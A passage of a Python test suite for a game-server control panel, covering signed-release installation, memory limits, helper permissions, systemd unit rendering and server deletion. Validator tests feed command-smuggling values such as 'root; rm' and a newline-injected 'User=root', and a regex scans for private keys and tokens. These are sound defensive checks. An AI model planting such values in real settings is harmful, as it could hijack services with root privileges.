                    **{f"GIT_{who}_{what}": "x@example.com" for who in ("AUTHOR", "COMMITTER") for what in ("NAME", "EMAIL")}}
        for folder in ("home", "bin", "up"):
            os.mkdir(f"{self.dir}/{folder}")
        for name, does in (("apt-get", ":"), ("sudo", 'if [ "$1" = bash ]; then echo "installs $(cat "$HOME/classypanel/what")"; else "$@"; fi')):
            with open(f"{self.dir}/bin/{name}", "w") as f:
                f.write(f"#!/bin/bash\n{does}\n")
            os.chmod(f"{self.dir}/bin/{name}", 0o755)
        for key in ("right", "wrong"):
            subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", f"{self.dir}/{key}"], check=True)
        with open(f"{self.dir}/right.pub") as f:
            mine = " ".join(f.read().split()[:2])
        with open(os.path.join(ROOT, "site/get.sh")) as f:
            script = f.read()
        script = re.sub(r"ssh-ed25519 [A-Za-z0-9+/=]+", lambda _: mine, script, count=1).replace("https://github.com/classy117/classypanel.git", f"{self.dir}/up")
        with open(f"{self.dir}/get.sh", "w") as f:
            f.write(script)
        self.git("init", "-q", "-b", "main")

    def git(self, *command, text=None):
        return subprocess.run(["git", "-C", f"{self.dir}/up", *command], env=self.env, input=text, capture_output=True, text=True, check=True).stdout

    def release(self, version, what, key="right", signed_for=None):
        with open(f"{self.dir}/up/what", "w") as f:
            f.write(what)
        self.git("add", "what")
        self.git("commit", "-q", "--allow-empty", "-m", what)
        tree = self.git("rev-parse", "HEAD^{tree}").strip()
        text = signed_for or f"classypanel {version}\ntree {tree}\n"
        signature = subprocess.run(["ssh-keygen", "-q", "-Y", "sign", "-n", "classypanel-release", "-f", f"{self.dir}/{key}"], input=text, capture_output=True, text=True, check=True).stdout
        self.git("tag", "-a", f"v{version}", "-F", "-", text=text + signature)
        return text

    def get(self):
        done = subprocess.run(["setsid", "bash", f"{self.dir}/get.sh"], env=self.env, stdin=subprocess.DEVNULL, capture_output=True, text=True, timeout=60)
        return done.returncode, done.stdout + done.stderr

    def test_only_what_was_signed(self):
        first = self.release("1.0.0", "one")
        self.assertIn("installs one", self.get()[1])
        self.release("1.1.0", "two")
        self.release("1.2.0", "bad", key="wrong")
        self.release("1.3.0", "worse", signed_for=first)  # a real signature, of other files
        code, said = self.get()
        self.assertIn("installs two", said)
        self.assertNotIn("bad", said)

    def test_nothing_signed(self):
        self.release("1.0.0", "bad", key="wrong")
        code, said = self.get()
        self.assertNotEqual(code, 0)
        self.assertNotIn("installs", said)

    def test_the_same_key_everywhere(self):
        keys = []
        for name in ("site/get.sh", "deploy/release-signers"):
            with open(os.path.join(ROOT, name)) as f:
                keys.append(re.search(r"ssh-ed25519 [A-Za-z0-9+/=]+", f.read())[0])
        self.assertEqual(*keys)


class RoomTest(unittest.TestCase):
    """Any number of games can be on, as long as the memory is there."""

    def setUp(self):
        sys.path.insert(0, f"{ROOT}/app")
        import room
        sys.path.pop(0)
        self.room, self.free, self.anon = room, 14, {}
        self.found = {"mc": {"Id": "mc", "ActiveState": "active", "MemoryMax": "infinity", "ExecStart": "java -Xmx5G -jar x.jar", "ControlGroup": "/mc"},
                      "pz": {"Id": "pz", "ActiveState": "inactive", "MemoryMax": str(6 * 2 ** 30), "ControlGroup": ""},
                      "third": {"Id": "third", "ActiveState": "inactive", "MemoryMax": str(4 * 2 ** 30), "ControlGroup": ""}}
        self.anon["mc"] = 1
        real = lambda path: f"MemTotal: {16 * 2 ** 20} kB\nMemAvailable: {int(self.free * 2 ** 20)} kB" if path == "/proc/meminfo" else f"anon {self.anon[path.split('/')[-2]] * 2 ** 30}\nfile 9" if path.endswith("memory.stat") else ""  # noqa: E731
        for name, value in (("ask", lambda units: self.found), ("text", real)):
            patch = unittest.mock.patch.object(room, name, value)
            patch.start()
            self.addCleanup(patch.stop)

    def test_two_fit_and_three_do_not(self):
        self.assertIsNone(self.room.short("pz", ["mc", "third"]))
        self.free = 9  # minecraft has 1 now, and can still get nearly 5 more
        wants, left, on = self.room.short("pz", ["mc", "third"])
        self.assertEqual((wants // 2 ** 30, left // 2 ** 30, on), (6, 4, ["mc"]))
        self.free, self.found["third"]["ActiveState"] = 14, "activating"
        self.assertEqual(self.room.short("pz", ["mc", "third"])[2], ["mc", "third"])

    def test_alone_it_always_starts(self):
        self.free, self.found["mc"]["ActiveState"] = 1, "inactive"
        self.assertIsNone(self.room.short("pz", ["mc", "third"]))
        del self.found["pz"]["MemoryMax"]
        self.found["mc"]["ActiveState"] = "active"
        self.assertIsNone(self.room.short("pz", ["mc"]))  # nothing says what it may use

    def test_memory_a_game_could_share_is_its_own(self):
        """Zomboid's Java keeps the game's memory that way, so without it that would count as the computer's own."""
        with tempfile.TemporaryDirectory() as folder:
            os.mkdir(f"{folder}/pz")
            with open(f"{folder}/pz/memory.stat", "w") as f:
                f.write("anon 100\nfile 70\nshmem 30\ninactive_anon 9\n")
            with open(f"{folder}/pz/memory.stat") as f, unittest.mock.patch.object(self.room, "text", lambda path: f.read()):
                self.assertEqual(self.room.used({"ControlGroup": "/pz"}), 130)

    def test_what_is_on_itself_gives_back_what_it_has(self):
        self.free, self.found["pz"]["ActiveState"], self.found["pz"]["ControlGroup"], self.anon["pz"] = 7, "active", "/pz", 4
        self.assertIsNone(self.room.short("pz", ["mc"]))

    def test_the_picture_and_the_answer_agree(self):
        """The page draws look(), and short() says no: always the same sums."""
        for self.free in range(1, 16):
            for mc, pz in ((3, 4), (5, 6), (9, 6), (5, 2)):
                self.found["mc"]["ExecStart"], self.found["pz"]["MemoryMax"] = f"java -Xmx{mc}G -jar x.jar", str(pz * 2 ** 30)
                now = self.room.look(["mc", "pz"], 2 ** 29)
                self.assertEqual(self.room.short("pz", ["mc"], 2 ** 29) is None, now["system"] + sum(one["most"] for one in now["each"].values()) <= now["total"], (self.free, mc, pz))
        self.assertEqual((now["each"]["mc"]["on"], now["each"]["mc"]["used"], now["each"]["pz"]["on"]), (True, 2 ** 30, False))

    def test_only_a_clear_no_stops_a_service(self):
        for unit in ("deploy/zomboid/zomboid.service", "deploy/zomboid/minecraft-room.conf"):
            with open(f"{ROOT}/{unit}") as f:
                line = re.search(r"^ExecStartPre=\+/bin/sh -c '(.*room\.py.*)'$", f.read(), re.M)[1].replace("$$", "$")
            with tempfile.TemporaryDirectory() as folder:
                for code, starts in ((0, 0), (75, 1), (1, 0), (2, 0)):
                    with open(f"{folder}/room.py", "w") as f:
                        f.write(f"raise SystemExit({code})")
                    self.assertEqual(subprocess.run(["sh", "-c", line.replace("/opt/classypanel", folder)]).returncode, starts, (unit, code))
        done = subprocess.run([sys.executable, "-I", f"{ROOT}/app/room.py", "x.service"], capture_output=True, text=True, env={"CLASSYPANEL_CONFIG": "/nonexistent", "PATH": "/usr/bin:/bin"})
        self.assertEqual(done.returncode, 0, done.stderr)


class DemoTest(unittest.TestCase):
    """The Windows app's demo is the panel's own page, with the files listed in demo.rs. One that's missing there breaks the whole page."""

    def test_it_has_every_script_and_style_of_the_page(self):
        with open(f"{ROOT}/app/static/index.html", encoding="utf-8") as f:
            needs = set(re.findall(r'<(?:script|img)[^>]* src="(/[^"?]+)"|<link rel="stylesheet" href="(/[^"?]+)"', f.read()))
        with open(f"{ROOT}/desktop/src/demo.rs", encoding="utf-8") as f:
            served = set(re.findall(r'"(/[\w.-]+\.\w+)"', f.read()))
        needs = {one or other for one, other in needs}
        self.assertIn("/app.js", needs)
        self.assertEqual(needs - served, set())

    def test_the_websites_demo_is_put_together(self):
        """site/build.sh and demo.rs put demo.js in front of minecraft.js, and the website is in a folder, so nothing may ask for an address from the top."""
        with tempfile.TemporaryDirectory() as out:
            done = subprocess.run(["bash", f"{ROOT}/site/build.sh", out], capture_output=True, text=True)
            self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
            with open(f"{out}/demo/index.html", encoding="utf-8") as f:
                page = f.read()
            asks = re.findall(r'<(?:script|img|link)[^>]* (?:src|href)="([^"]+)"', page)
            self.assertLess(asks.index("demo.js"), asks.index("minecraft.js"))
            self.assertEqual([one for one in asks if one.startswith("/") or not os.path.exists(f"{out}/demo/{one}")], [])
            with open(f"{out}/demo/style.css", encoding="utf-8") as f:
                self.assertNotRegex(f.read(), r"url\(['\"]?/")
        with open(f"{ROOT}/app/static/index.html", encoding="utf-8") as f:
            self.assertIn('<script src="/minecraft.js"></script>', f.read())


class OlderBashTest(unittest.TestCase):
    """bash 5.2, on Ubuntu 24.04 and Debian 12, can't read an apostrophe inside ${...} in a here-document. 5.3 can, so running it here wouldn't tell."""

    def test_no_apostrophe_in_a_default(self):
        for folder, _, names in os.walk(ROOT):
            for name in (n for n in names if n.endswith(".sh")):
                with open(os.path.join(folder, name), encoding="utf-8") as f:
                    self.assertEqual(re.findall(r"\$\{\w+:?[-=+?][^}\"]*'[^}]*\}", f.read()), [], name)


class NamesTest(unittest.TestCase):
    """Nothing here says whose computer it was made on: names live in each computer's own servers.json."""

    FINE = re.compile(r"10\.0\.0\.[09]\b|192\.168\.0\.0\b|192\.168\.1\.20\b|noreply@|@[\w.-]+\.(?:service|invalid|example)\b|@example\.|tail1234\.ts\.net|/home/you\b")
    PRIVATE = re.compile(r"\b(?:192\.168|10\.\d+)\.\d+\.\d+\b|[\w.+-]+@[a-zA-Z][\w-]*\.[a-z]{2,}\b|\btail[0-9a-f]{4,}\.ts\.net|/home/[a-z]\w*|C:\\Users\\\w+"
                         r"|claude\.ai/|-----BEGIN [A-Z ]*PRIVATE KEY|\bgh[pousr]_\w{20}|\btskey-")

    def test_nothing_private(self):
        checked = 0
        for folder, folders, names in os.walk(ROOT):
            folders[:] = [f for f in folders if f not in (".git", "__pycache__") and os.path.join(folder, f) != f"{ROOT}/tests/lists"]
            for name in names:
                path = os.path.join(folder, name)
                with open(path, "rb") as f:
                    data = f.read()
                if b"\0" in data:
                    continue
                checked += 1
                found = self.PRIVATE.findall(self.FINE.sub("", data.decode("utf-8")))
                self.assertEqual(found, [], os.path.relpath(path, ROOT))
        self.assertGreater(checked, 80)


class RenderTest(unittest.TestCase):
    """deploy/render.py fills this computer's settings into the units, and nothing about one computer is left in them."""

    def render(self, change=None):
        with open(f"{ROOT}/deploy/servers.json") as f:
            config = json.load(f)
        if change:
            change(config)
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        with open(f"{d}/servers.json", "w") as f:
            json.dump(config, f)
        run = lambda *args: subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/render.py", *args], capture_output=True, text=True)
        return run(f"{d}/servers.json", f"{ROOT}/deploy/servers.json", f"{d}/out"), run("--env", f"{d}/servers.json", f"{ROOT}/deploy/servers.json"), d

    def test_the_files_name_no_computer(self):
        for name in os.listdir(f"{ROOT}/deploy"):
            if name.endswith((".service", ".socket", ".timer", ".path", ".conf", ".rules")):
                with open(f"{ROOT}/deploy/{name}") as f:
                    text = f.read()
                self.assertNotIn("/opt/minecraft", text, name)
                self.assertNotRegex(text, r"User=minecraft|\b(25565|25575|8090)\b|homebase|deskpc", name)

    def test_another_computer(self):
        def change(config):
            config["port"] = 9000
            config["servers"][0].update(base="/srv/mc", user="mc", unit="mc.service", game_port=25600, rcon_port=25601)
        files, env, d = self.render(change)
        self.assertEqual(files.returncode, 0, files.stderr)
        everything = ""
        for name in os.listdir(f"{d}/out"):
            with open(f"{d}/out/{name}") as f:
                everything += f.read()
        self.assertNotRegex(everything, r"@[A-Z_]+@|/opt/minecraft|User=minecraft\b")
        self.assertIn("ReadWritePaths=/srv/mc\n", everything)
        self.assertIn('unit == "mc.service"', everything)
        self.assertIn("Environment=DOORMAN_PORT=25600", everything)
        self.assertIn("MC_RCON_PORT=25601", everything)
        self.assertIn("MC_BASE=/srv/mc\nMC_USER=mc\nMC_UNIT=mc.service\nMC_GAME_PORT=25600\nMC_RCON_PORT=25601\nPANEL_PORT=9000\n", env.stdout)

    def test_every_java_the_panel_asks_for_may_be_installed(self):
        with open(f"{ROOT}/deploy/50-classypanel.rules") as rules, open(f"{ROOT}/deploy/java.sh") as script:
            allowed, known = re.search(r"classypanel-java@\(([\d|]+)\)", rules.read())[1], re.search(r"case \S+ in ([\d|]+)\)", script.read())[1]
        self.assertEqual((allowed, known), ("|".join(map(str, panel.JAVAS)),) * 2)

    def test_a_setting_missing_from_an_old_servers_json_comes_from_the_new_one(self):
        def change(config):
            del config["servers"][0]["base"], config["servers"][0]["user"]
        files, env, d = self.render(change)
        self.assertIn("MC_BASE=/opt/minecraft\nMC_USER=minecraft\n", env.stdout)

    def test_a_setting_that_could_break_a_unit_is_refused(self):
        for key, value in (("base", "/srv/mc\nUser=root"), ("base", "/srv/../etc"), ("user", "root; rm"), ("unit", "mc"),
                           ("rcon_port", 70000), ("game_port", "1 2")):
            files, env, d = self.render(lambda config: config["servers"][0].update({key: value}))
            self.assertNotEqual(files.returncode, 0, (key, value))
            self.assertNotEqual(env.returncode, 0, (key, value))
            self.assertFalse(os.path.exists(f"{d}/out"), (key, value))


class OwnersOnlyTest(unittest.TestCase):
    """Another server that the owner adds isn't for the helpers, who were invited for the one that was there."""
    setUp = PanelTest.setUp
    more_env = {}

    def settings(self, config):
        first = config["servers"][0]
        config["servers"].append({**first, "id": "minecraft2", "tab": "secret", "name": "secretcraft", "unit": "minecraft2.service", "log_tags": ["mc-backup-minecraft2"]})
        next(s for s in config["servers"] if s["id"] == "zomboid")["unit"] = "zomboid.service"
        self.more_env = {"CLASSYPANEL_TRASH": f"{self.dir}/trash.json"}

    def test_a_helper_never_finds_it(self):
        self.sign_in()
        self.assertEqual([s["id"] for s in self.ask("/api/state")[1]["servers"]], ["minecraft", "minecraft2", "zomboid"])
        self.assertEqual(self.ask("/api/state?server=minecraft2")[1]["name"], "secretcraft")
        for role, console in (("moderator", True), ("viewer", False)):
            _, code = self.ask("/api/helpers", {"do": "add", "name": role, "role": role, "console": console})
            owner, self.cookie = self.cookie, ""
            self.ask("/api/join", {"code": code["code"], "password": "a long password"})
            self.cookie = self.headers["Set-Cookie"].split(";")[0]
            for path in ("/api/state", "/api/about", "/api/alerts", "/api/minecraft/events", "/api/state?server=minecraft"):
                status, answer = self.ask(path)
                self.assertEqual(status, 200, path)
                self.assertNotRegex(json.dumps(answer), "minecraft2|secret", path)
            for path in ("/api/state?server=minecraft2", "/api/minecraft2/events", "/api/minecraft2/history", "/api/minecraft2/search?q=joined", "/api/minecraft2/search?q=joined&in=chat",
                         "/api/minecraft2/person?player=" + "0" * 32 + "&name=Someone", "/api/minecraft2/skin?player=" + "0" * 32):
                self.assertEqual(self.ask(path)[0], 404, path)
            self.assertEqual(self.ask("/api/minecraft2/files", {"op": "players"})[0], 404)
            for action in panel.HELPER_ACTIONS["moderator"]:
                self.assertIn(self.ask(f"/api/minecraft2/{action}", {"command": "list"})[0], (403, 404), action)
            self.assertIn(self.ask("/api/minecraft/start", {"instead": ["minecraft2"]})[0], (403, 404))
            if role == "moderator":  # starting theirs when it doesn't fit next to it
                self.put("show-minecraft.service", f"Id=minecraft.service\nActiveState=inactive\nMemoryMax={2 ** 50}\n")
                self.put("show-minecraft2.service", f"Id=minecraft2.service\nActiveState=active\nMemoryMax={2 ** 50}\n")
                status, answer = self.ask("/api/minecraft/start", {})
                self.assertEqual((status, list(answer)), (409, ["error"]))
                self.assertIn("while another server is on", answer["error"])
                for unit in ("minecraft", "minecraft2"):
                    os.remove(f"{self.dir}/show-{unit}.service")
            self.cookie = owner
        self.assertEqual(self.ask("/api/state?server=minecraft2")[0], 200)  # and the owner still does
        self.assertFalse([c for c in self.calls() if "minecraft2" in c])

    def test_the_owner_chooses_what_each_one_sees(self):
        self.sign_in()
        owner = self.cookie
        listed = lambda: {h["name"]: h["servers"] for h in self.ask("/api/helpers", {"do": "list"})[1]["helpers"]}  # noqa: E731
        def kept():
            with open(os.path.join(self.dir, "helpers.json")) as f:
                return json.load(f)
        def join(name, role="viewer", **more):
            made = self.ask("/api/helpers", {"do": "add", "name": name, "role": role, **more})[1]
            self.cookie = ""
            self.ask("/api/join", {"code": made["code"], "password": "a long password"})
            theirs, self.cookie = self.headers["Set-Cookie"].split(";")[0], owner
            return made["id"], theirs
        def seen(cookie):
            self.cookie = cookie
            tabs, about = self.ask("/api/state")[1], self.ask("/api/about")[1]["servers"]
            self.cookie = owner
            self.assertEqual([s["id"] for s in tabs["servers"]], [s["id"] for s in about])
            return [s["id"] for s in about]
        (old, first), (one, second) = join("old"), join("new", "moderator", servers=["minecraft2"])
        answer = self.ask("/api/helpers", {"do": "list"})[1]
        self.assertEqual(answer["all"], [{"id": "minecraft", "tab": "minecraft"}, {"id": "minecraft2", "tab": "secret"}, {"id": "zomboid", "tab": "zomboid"}])
        self.assertEqual(listed(), {"old": ["minecraft", "zomboid"], "new": ["minecraft2"]})
        self.assertNotIn("servers", kept()[old])
        self.assertEqual((seen(first), seen(second)), (["minecraft", "zomboid"], ["minecraft2"]))
        # The first one is as hidden as another one: not a word of it, and nothing to press.
        self.cookie = second
        for path in ("/api/state", "/api/state?server=minecraft2", "/api/about", "/api/alerts", "/api/minecraft2/events"):
            status, answer = self.ask(path)
            self.assertEqual(status, 200, path)
            self.assertNotRegex(json.dumps(answer), '"(id|server)": "(minecraft|zomboid)"|knoxtown', path)
        for path in ("/api/state?server=minecraft", "/api/zomboid/events", "/api/minecraft/history", "/api/minecraft/search?q=joined"):
            self.assertEqual(self.ask(path)[0], 404, path)
        for action in panel.HELPER_ACTIONS["moderator"]:
            self.assertIn(self.ask(f"/api/minecraft/{action}", {"command": "say hi"})[0], (403, 404), action)
        self.assertEqual(self.ask("/api/helpers", {"do": "servers", "id": one, "servers": ["minecraft"]})[0], 403)
        self.put("show-minecraft2.service", f"Id=minecraft2.service\nActiveState=inactive\nMemoryMax={2 ** 50}\n")
        self.put("show-minecraft.service", f"Id=minecraft.service\nActiveState=active\nMemoryMax={2 ** 50}\n")
        status, answer = self.ask("/api/minecraft2/start", {})
        self.assertEqual((status, list(answer)), (409, ["error"]))
        self.assertIn("while another server is on", answer["error"])
        for unit in ("minecraft", "minecraft2"):
            os.remove(f"{self.dir}/show-{unit}.service")
        self.cookie = owner
        # A change counts right away, for someone who is looking at it too.
        self.assertEqual(self.ask("/api/helpers", {"do": "servers", "id": old, "servers": ["zomboid", "minecraft2"]})[0], 200)
        self.assertEqual((seen(first), kept()[old]["servers"]), (["minecraft2", "zomboid"], ["minecraft2", "zomboid"]))
        for bad in ([], None, "minecraft", ["minecraft9"], [3], [["minecraft"]]):
            self.assertEqual(self.ask("/api/helpers", {"do": "servers", "id": old, "servers": bad})[0], 400, bad)
            self.assertEqual(self.ask("/api/helpers", {"do": "add", "name": "bad", "role": "viewer", "servers": bad})[0], 400, bad)
        self.assertEqual(listed(), {"old": ["minecraft2", "zomboid"], "new": ["minecraft2"]})
        # One that's off the list for a while is still theirs afterwards, whatever is chosen meanwhile.
        self.assertEqual(self.ask("/api/servers", {"removed": ["zomboid"]})[0], 200)
        answer = self.ask("/api/helpers", {"do": "servers", "id": old, "servers": ["minecraft"]})[1]
        self.assertEqual(([s["id"] for s in answer["all"]], listed()["old"]), (["minecraft", "minecraft2"], ["minecraft"]))
        # With one server there's nothing to choose, unless someone can't see it.
        self.put("show-minecraft.service", "Id=minecraft.service\nActiveState=inactive\n")
        self.assertEqual(self.ask("/api/servers", {"removed": ["zomboid", "minecraft"]})[0], 200)
        self.assertEqual([s["id"] for s in self.ask("/api/helpers", {"do": "list"})[1]["all"]], ["minecraft2"])
        self.assertEqual(listed(), {"old": [], "new": ["minecraft2"]})
        late = self.ask("/api/helpers", {"do": "add", "name": "late", "role": "viewer"})[1]["id"]
        self.assertEqual(kept()[late]["servers"], ["minecraft2"])
        self.ask("/api/helpers", {"do": "servers", "id": old, "servers": ["minecraft2"]})
        self.assertEqual(self.ask("/api/helpers", {"do": "list"})[1]["all"], [])
        self.ask("/api/servers", {"removed": []})
        self.assertEqual(listed(), {"late": ["minecraft2"], "new": ["minecraft2"], "old": ["minecraft", "minecraft2", "zomboid"]})
        # Deleted for good, it's in nobody's list any more.
        self.put("trash.json", json.dumps({"trash": [], "gone": ["minecraft2"]}))
        self.ask("/api/servers", {})
        self.assertEqual({h["name"]: h["servers"] for h in kept().values()}, {"late": [], "new": [], "old": ["minecraft", "zomboid"]})


for name in ("launch", "stop", "put", "ask", "sign_in", "calls"):
    setattr(OwnersOnlyTest, name, vars(PanelTest)[name])


class SeveralServersTest(unittest.TestCase):
    """More than one Minecraft server: each has everything of its own, and the first one's files stay what they were."""

    def config(self, *more, **change):
        sys.path.insert(0, f"{ROOT}/deploy")
        import render
        sys.path.pop(0)
        with open(f"{ROOT}/deploy/servers.json") as f:
            config = json.load(f)
        for n in more:
            config["servers"].append({**render.entry(config, f"minecraft{n}"), "game_port": 25564 + n, "rcon_port": 25574 + n, **change})
        return config

    def render(self, config):
        d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, d)
        with open(f"{d}/servers.json", "w") as f:
            json.dump(config, f)
        ran = subprocess.run([sys.executable, "-I", f"{ROOT}/deploy/render.py", f"{d}/servers.json", f"{ROOT}/deploy/servers.json", f"{d}/out"], capture_output=True, text=True)
        files = {}
        for folder, _, names in os.walk(f"{d}/out"):
            for name in names:
                with open(os.path.join(folder, name)) as f:
                    files[os.path.relpath(os.path.join(folder, name), f"{d}/out")] = f.read()
        return ran, files

    def test_the_first_one_does_not_notice(self):
        one, two = self.render(self.config())[1], self.render(self.config(2, 3))[1]
        shared = {"50-classypanel.rules", "classypanel-lists@.service", "classypanel-router.service", "classypanel-updates.service"}
        self.assertEqual({name for name in one if one[name] != two[name]}, shared)
        self.assertNotRegex("".join(one.values()), r"(?<!like )minecraft2")

    def test_the_other_one_has_its_own(self):
        config = self.config(2)
        _, files = self.render(config)
        extra = {name: text for name, text in files.items() if "minecraft2" in name}
        self.assertEqual(len(extra), 11 + 4 + 5 + 2)
        for name, text in extra.items():
            text = "\n".join(line for line in text.splitlines() if not line.startswith(("#", "SocketUser=minecraft")))
            self.assertNotRegex(text, r"/opt/minecraft[/ ]|/opt/minecraft$|\bminecraft(-|\.service)|User=minecraft\n|=mc-[a-z]+\n|255[67]5|classypanel-(files|download)\.sock|@[A-Z]+@", name)
        for key in ("backup_unit", "test_unit", "restore_unit", "delete_unit"):
            self.assertIn(config["servers"][1][key], files)
        self.assertIn("ListenStream=/run/classypanel-minecraft2-copies.sock\n", files["classypanel-minecraft2-copies.socket"])
        self.assertIn("SocketUser=minecraft\n", files["classypanel-minecraft2-copies.socket"])  # who the copy keys sign in as
        self.assertIn("MC_BASE=/opt/minecraft2 COPIES_SIDE=minecraft2\nUser=minecraft2\n", files["classypanel-minecraft2-copies@.service"])
        for key in ("files_socket", "download_socket"):
            self.assertIn(f"ListenStream={config['servers'][1][key]}\n", "".join(extra.values()))
        self.assertIn(f"truncate:{config['servers'][1]['backup_list']}\n", files["minecraft2-backup-list.service"])
        self.assertIn("SyslogIdentifier=mc-restore-minecraft2\n", files["minecraft2-restore@.service"])
        rules = files["50-classypanel.rules"]
        self.assertIn('(unit == "minecraft.service" || unit == "minecraft2.service") && (verb', rules)
        self.assertIn("/^(minecraft|minecraft2)-(restore|delete)@", rules)

    def test_two_never_share_anything(self):
        for change in ({"game_port": 25565}, {"rcon_port": 25575}, {"rcon_port": 8090}, {"base": "/opt/minecraft"}, {"base": "/opt/minecraft/two"}, {"user": "minecraft"}, {"unit": "ssh.service"}):
            ran, files = self.render(self.config(2, **change))
            self.assertNotEqual(ran.returncode, 0, change)
            self.assertFalse(files, change)

    def install(self, root, source=ROOT, more=()):
        """The real install.sh, with every folder it writes to somewhere else, and nothing real started."""
        for folder in ("etc/polkit-1/rules.d", "etc/systemd/system", "etc/classypanel", "opt", "var/lib", "run", "bin"):
            os.makedirs(f"{root}/{folder}", exist_ok=True)
        config = self.config(*more)
        for server in config["servers"]:
            base = server["base"] = f"{root}/opt/{server['id']}"
            if os.path.exists(base):
                continue
            for folder in ("tools/mcrcon", "backups", "server"):
                os.makedirs(f"{base}/{folder}")
            for name in ("tools/backup.sh", "tools/rcon.pass", "tools/mcrcon/mcrcon", "server/fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar"):
                with open(f"{base}/{name}", "w") as f:
                    f.write("KEEP=12\n")
            with open(f"{root}/etc/systemd/system/{server['unit']}", "w") as f:
                f.write(f"[Service]\nExecStart=/usr/bin/java -Xmx{4 if server['id'] == 'minecraft' else 2}G -jar fabric-server-mc.26.4-loader.0.20.1-launcher.1.1.2.jar nogui\n")
        if not os.path.exists(f"{root}/etc/classypanel/servers.json"):
            with open(f"{root}/etc/classypanel/servers.json", "w") as f:
                json.dump(config, f, indent=2)
        for name, does in {"systemctl": f'echo "$*" >> {root}/calls; [ "$1" != is-active ]', "id": "echo 0", "chgrp": "", "chown": "", "ss": "", "crontab": "", "sshd": "", "curl": "", "hostname": "echo 127.0.0.1",
                           "runuser": 'shift 3; exec "$@"', "install": 'a=(); while [ $# -gt 0 ]; do case $1 in -o|-g) shift;; *) a+=("$1");; esac; shift; done; exec /usr/bin/install "${a[@]}"'}.items():
            with open(f"{root}/bin/{name}", "w") as f:
                f.write(f"#!/bin/bash\n{does}\n")
            os.chmod(f"{root}/bin/{name}", 0o755)
        copy = f"{root}/source"
        shutil.rmtree(copy, ignore_errors=True)
        shutil.copytree(source, copy, ignore=shutil.ignore_patterns(".git", "desktop", "brand", "tests", "__pycache__"))
        for name in ("install.sh", "deploy/copies.sh"):
            with open(f"{copy}/{name}") as f:
                text = re.sub(r"(?<![\w$}])/(etc|opt|var/lib|run)/", rf"{root}/\1/", f.read())
            with open(f"{copy}/{name}", "w") as f:
                f.write(text)
        ran = subprocess.run(["bash", f"{copy}/install.sh"], capture_output=True, text=True, stdin=subprocess.DEVNULL, env={"PATH": f"{root}/bin:/usr/bin:/bin", "HOME": root})
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        return ran.stdout + ran.stderr

    def test_the_installer(self):
        root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, root)
        said = self.install(root, more=(2,))
        self.assertNotRegex(said, "didn't|isn't one I know")
        units = f"{root}/etc/systemd/system"
        self.assertEqual(sorted(os.listdir(f"{units}/minecraft2.service.d")), ["classypanel-doorman.conf", "classypanel-mods.conf", "classypanel-room.conf", "classypanel-save.conf", "classypanel-start.conf"])
        self.assertIn("classypanel-room.conf", os.listdir(f"{units}/minecraft.service.d"))
        for name, memory in (("minecraft", "4G"), ("minecraft2", "2G")):
            with open(f"{root}/opt/classypanel/{name}-command") as f:
                self.assertIn(f"-Xmx{memory} ", f.read())
            self.assertTrue(os.path.isdir(f"{root}/opt/{name}/panel-files"))
        with open(f"{units}/classypanel.service.d/minecraft2.conf") as f:
            self.assertIn(f"LoadCredential=minecraft2-rcon:/run/classypanel-passwords/minecraft2-rcon\n", f.read())
        with open(f"{root}/calls") as f:
            calls = f.read()
        self.assertIn("enable -q --now minecraft2-check.timer minecraft2-backup.timer\n", calls)
        self.assertNotRegex(calls, r"(stop|start|restart) (.* )?minecraft2?(\.service)?( |\n)")  # the games themselves are left alone
        # One whose password is gone doesn't take the panel or the first one along.
        os.remove(f"{root}/opt/minecraft2/tools/rcon.pass")
        self.assertIn("minecraft2 didn't update", self.install(root))
        self.assertFalse(os.path.exists(f"{units}/classypanel.service.d/minecraft2.conf"))

    def trash(self, root, what):
        """The real trash.py on that made-up computer."""
        path = f"{root}/source/deploy/trash.py"
        with open(path) as f:
            text = f.read()
        if root not in text:
            with open(path, "w") as f:
                f.write(re.sub(r"(?<![\w$}])/(etc|opt|var/lib|run)/", rf"{root}/\1/", text))
            for name, does in {"userdel": f'echo "userdel $*" >> {root}/calls', "ufw": f'echo "ufw $*" >> {root}/calls; echo Status: active'}.items():
                with open(f"{root}/bin/{name}", "w") as f:
                    f.write(f"#!/bin/bash\n{does}\n")
                os.chmod(f"{root}/bin/{name}", 0o755)
        return subprocess.run([sys.executable, "-I", path, what], capture_output=True, text=True, stdin=subprocess.DEVNULL, env={"PATH": f"{root}/bin:/usr/bin:/bin", "HOME": root})

    def everything(self, root):
        """Every file on it and what it says, besides the panel's own that change whenever it's installed."""
        found = {}
        for at, _, names in os.walk(root):
            for name in names:
                path = os.path.join(at, name)
                if not re.match(rf"{root}/(source|bin|calls|var/lib/classypanel/trash)", path):
                    with open(path, "rb") as f:
                        found[path[len(root):]] = f.read()
        return found

    def test_deleting_one(self):
        root = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, root)
        self.install(root, more=(2, 3))
        units, settings = f"{root}/etc/systemd/system", f"{root}/etc/classypanel/servers.json"
        for name in ("deploy/render.py", "install.sh"):
            with open(f"{root}/source/{name}") as f:
                text = f.read()
            with open(f"{root}/source/{name}", "w") as f:
                f.write(text if root in text else re.sub(r"(?<![\w$}])/(etc|opt|var/lib|run)/", rf"{root}/\1/", text))
        os.makedirs(f"{units}/minecraft2-backup.timer.d")
        with open(f"{units}/minecraft2-backup.timer.d/classypanel-times.conf", "w") as f:
            f.write("[Timer]\nOnCalendar=\nOnCalendar=*-*-* 04:00:00\n")
        self.trash(root, "")
        self.install_again(root)
        before = self.everything(root)
        known = lambda: json.loads(self.everything_of(f"{root}/var/lib/classypanel/trash.json"))  # noqa: E731
        ids = lambda: [s["id"] for s in json.loads(self.everything_of(settings))["servers"]]  # noqa: E731
        for bad in ("delete-minecraft", "delete-../minecraft2", "delete-minecraft1", "restore-minecraft2", "delete-minecraft4", "empty-minecraft2", "purge", ""):
            ran = self.trash(root, bad)
            self.assertNotEqual(ran.returncode, 0, bad)
            self.assertIn("ERROR: ", ran.stderr)
        self.assertEqual(self.everything(root), before)
        # While something else is going on, or while it's on, nothing happens.
